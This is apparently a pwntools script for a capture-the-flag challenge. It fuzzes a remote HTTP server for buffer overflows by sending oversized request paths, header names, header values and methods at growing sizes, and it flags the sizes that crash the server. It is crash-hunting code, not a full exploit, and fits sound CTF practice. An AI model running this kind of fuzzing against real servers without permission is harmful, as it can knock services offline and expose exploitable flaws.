#!/usr/bin/env python3
from pwn import *

context.log_level = 'error'

HOST = '58fbf0ab4786d7a6.chal.ctf.ae'
PORT = 443

def test_overflow(data_func, name):
    print(f"\nTesting {name}:")
    for size in [10, 50, 100, 200, 500, 1000, 2000, 5000]:
        try:
            io = remote(HOST, PORT, level='error')
            io.send(data_func(size))
            response = io.recvall(timeout=1)
            io.close()
            
            if not response:
                print(f"  Size {size}: No response (crashed?)")
                return size
            elif b"Bad Request" in response:
                print(f"  Size {size}: Bad Request")
            elif b"404" in response:
                print(f"  Size {size}: 404")
            else:
                print(f"  Size {size}: Other - {response[:50]}")
        except Exception as e:
            print(f"  Size {size}: Exception - {e}")
            return size
    return None

# Test different overflow locations
print("="*60)
test_overflow(
    lambda s: b"GET /" + b"A"*s + b" HTTP/1.1\r\nHost: test\r\n\r\n",
    "Path overflow"
)

print("\n" + "="*60)
test_overflow(
    lambda s: b"GET / HTTP/1.1\r\n" + b"A"*s + b": test\r\n\r\n",
    "Header name overflow"
)

print("\n" + "="*60)
test_overflow(
    lambda s: b"GET / HTTP/1.1\r\nHost: " + b"A"*s + b"\r\n\r\n",
    "Host header overflow"
)

print("\n" + "="*60)
test_overflow(
    lambda s: b"GET / HTTP/1.1\r\nX-Custom: " + b"A"*s + b"\r\n\r\n",
    "Custom header overflow"
)

print("\n" + "="*60)
test_overflow(
    lambda s: b"A"*s + b" / HTTP/1.1\r\nHost: test\r\n\r\n",
    "Method overflow"
)

print("\n" + "="*60)
test_overflow(
    lambda s: b"GET / HTTP/1.1\r\nHost: test\r\n" + b"X-Test: " + b"A"*s + b"\r\n"*10 + b"\r\n",
    "Multiple header overflow"
)
